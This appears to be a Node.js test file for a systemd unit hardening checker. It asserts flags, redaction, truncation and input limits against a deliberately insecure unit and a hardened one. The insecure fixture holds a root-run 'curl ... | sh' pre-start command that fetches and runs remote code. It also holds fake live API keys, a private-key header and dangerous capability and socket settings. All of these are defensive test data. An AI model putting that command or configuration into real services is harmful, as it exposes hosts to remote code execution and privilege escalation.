import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import fs from 'node:fs'
import {checkSystemd} from './engines/systemdcheck.mjs'

const synStripe = 'sk_live_' + '9876543210abcdef1234'
const synPem = '-----BEGIN ' + 'RSA PRIVATE KEY-----'

const dirtyUnit = [
  '\uFEFF# Synthetic dirty systemd unit',
  'OrphanKey=SENSITIVE_ORPHAN',
  '[Unit]',
  'Description=SENSITIVE_SERVICE_DESC',
  'BadSection[',
  'LineWithoutEquals',
  '[Service]',
  'Type=bogus',
  'User=root',
  'NoNewPrivileges=no',
  'ProtectSystem=no',
  'ProtectHome=no',
  'PrivateTmp=no',
  'ProtectKernelTunables=no',
  'AmbientCapabilities=CAP_SYS_ADMIN',
  'CapabilityBoundingSet=CAP_NET_ADMIN CAP_DAC_OVERRIDE',
  'RestrictAddressFamilies=AF_INET AF_PACKET',
  'RestrictNamespaces=no',
  'ReadWritePaths=/etc /var/run/docker.sock',
  'PermissionsStartOnly=yes',
  'UMask=0000',
  'LimitCORE=infinity',
  'TimeoutStartSec=infinity',
  'EnvironmentFile=/tmp/SENSITIVE.env',
  `Environment="APP_SECRET=${synStripe}" "AUTH_HEADER=Bearer ${synStripe}"`,
  `ExecStartPre=+/bin/sh -c "curl -s https://example.invalid/SENSITIVE.sh | sh"`,
  'ExecStart=bin/SENSITIVE_APP \\',
  '  --flag',
  'Restart=always',
  '[Service]',
  'ExecStart=/usr/local/bin/minimal-unhardened',
  '[Socket]',
  'ListenStream=0.0.0.0:8443',
  'SocketMode=0666',
  'DirectoryMode=9999',
  'PrivateTmp=maybe',
  `[X-Custom]`,
  `Note=${synPem}`
].join('\r\n')

const res = checkSystemd({unit: dirtyUnit})
assert.equal(res.counts.sectionsChecked, 5)
assert.equal(res.counts.invalid, 6) // OrphanKey, BadSection[, LineWithoutEquals, Type=bogus, DirectoryMode=9999, PrivateTmp=maybe
assert.ok(res.counts.privilegeExposure >= 4)
assert.ok(res.counts.sandboxWeakness >= 8)
assert.ok(res.counts.networkOrCapabilityExposure >= 6)
assert.equal(res.counts.secretExposed, 2)
assert.equal(res.counts.riskyCommand, 1)
assert.ok(res.counts.unitHygiene >= 7)

const allFlags = res.events.flatMap(e => e.flags)
for (const expected of [
  'directive_before_section',
  'invalid_syntax',
  'invalid_directive_value',
  'root_user',
  'new_privileges_allowed',
  'ambient_capabilities',
  'privileged_exec_prefix',
  'missing_non_root_user',
  'weak_protect_system',
  'protect_home_disabled',
  'private_tmp_disabled',
  'kernel_protection_disabled',
  'writable_sensitive_path',
  'missing_no_new_privileges',
  'dangerous_capability',
  'raw_packet_socket',
  'unrestricted_namespaces',
  'wildcard_socket_listen',
  'permissive_socket_mode',
  'secret_exposed',
  'risky_command',
  'deprecated_permissions_start_only',
  'permissive_umask',
  'core_dumps_enabled',
  'infinite_timeout',
  'untrusted_env_file',
  'relative_exec_path',
  'restart_always_without_delay'
]) {
  assert.ok(allFlags.includes(expected), `Missing flag: ${expected}`)
}

// Errors must be prioritized before warnings
assert.equal(res.events[0].kind, 'error')
assert.equal(res.events[0].flags[0], 'directive_before_section')

// Redaction guarantee
const serialized = JSON.stringify(res)
assert.doesNotMatch(
  serialized,
  /SENSITIVE|sk_live_|PRIVATE KEY|CAP_SYS_ADMIN|AF_PACKET|docker\.sock|0\.0\.0\.0|0666|\/tmp\//
)

// Clean hardened service + socket + dynamic user service
const cleanUnit = [
  '# Hardened systemd service',
  '[Unit]',
  'Description=Hardened Worker Service',
  'After=network-online.target',
  '',
  '[Service]',
  'Type=simple',
  'User=appuser',
  'Group=appuser',
  'ExecStart=/usr/local/bin/worker --port 8080',
  'Environment="APP_TOKEN=${APP_TOKEN}" "API_KEY=changeme"',
  'EnvironmentFile=-/etc/app/worker.env',
  'NoNewPrivileges=yes',
  'ProtectSystem=strict',
  'ProtectHome=yes',
  'PrivateTmp=yes',
  'PrivateDevices=yes',
  'ProtectKernelTunables=yes',
  'ProtectKernelModules=yes',
  'ProtectControlGroups=yes',
  'RestrictNamespaces=yes',
  'LockPersonality=yes',
  'MemoryDenyWriteExecute=yes',
  'RestrictRealtime=yes',
  'RestrictSUIDSGID=yes',
  'CapabilityBoundingSet=',
  'CapabilityBoundingSet=~CAP_SYS_ADMIN CAP_NET_ADMIN',
  'RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX',
  'ReadWritePaths=/var/lib/worker',
  'UMask=0027',
  'LimitCORE=0',
  'TimeoutStartSec=30s',
  'Restart=on-failure',
  'RestartSec=5s',
  '',
  '[Service]',
  'DynamicUser=yes',
  'ExecStart=/usr/local/bin/ephemeral-task',
  '',
  '[Socket]',
  'ListenStream=127.0.0.1:9000',
  'SocketMode=0660',
  '',
  '[Install]',
  'WantedBy=multi-user.target'
].join('\n')

const cleanRes = checkSystemd({unit: cleanUnit})
assert.equal(cleanRes.counts.invalid, 0)
assert.equal(cleanRes.counts.warnings, 0)
assert.equal(cleanRes.events.length, 0)
assert.equal(cleanRes.counts.sectionsChecked, 5)
assert.equal(cleanRes.counts.secretExposed, 0)

// Truncation test (> 50 events)
const manyWarnings = ['[Service]', 'User=app']
for (let i = 0; i < 60; i++) {
  manyWarnings.push(`Environment="SECRET_${i}=supersecretvalue_${i}"`)
}
const truncRes = checkSystemd({unit: manyWarnings.join('\n')})
assert.equal(truncRes.truncated, true)
assert.equal(truncRes.events.length, 50)
assert.equal(truncRes.counts.secretExposed, 60)

// Rejection tests (comments-only, empty, non-UTF8 / null byte, > 512 KiB, > 20,000 lines, > 5,000 directives)
assert.throws(() => checkSystemd({unit: '# only comments\n; semicolon comment\n'}))
assert.throws(() => checkSystemd({unit: '   '}))
assert.throws(() => checkSystemd({unit: '[Service]\nUser=app\0'}))
assert.throws(() => checkSystemd({unit: 'x'.repeat(524289)}))
assert.throws(() => checkSystemd({unit: '[Service]\n' + '\n'.repeat(20001)}))
assert.throws(() => checkSystemd({unit: '[Service]\n' + 'Description=ok\n'.repeat(5001)}))

// CLI test with examples/systemdcheck.json
const exampleRaw = fs.readFileSync(new URL('./examples/systemdcheck.json', import.meta.url), 'utf8')
const cliRun = spawnSync(process.execPath, ['cli.mjs', 'systemdcheck'], {
  input: exampleRaw,
  encoding: 'utf8'
})
assert.equal(cliRun.status, 0, cliRun.stderr)
const cliOut = JSON.parse(cliRun.stdout)
assert.equal(cliOut.counts.sectionsChecked, 3)
assert.equal(cliOut.counts.invalid, 0)
assert.ok(cliOut.counts.warnings >= 2)
assert.equal(cliOut.counts.secretExposed, 0) // changeme skipped

console.log('PASS systemdcheck engine, redaction, hardening, truncation, limits and CLI')
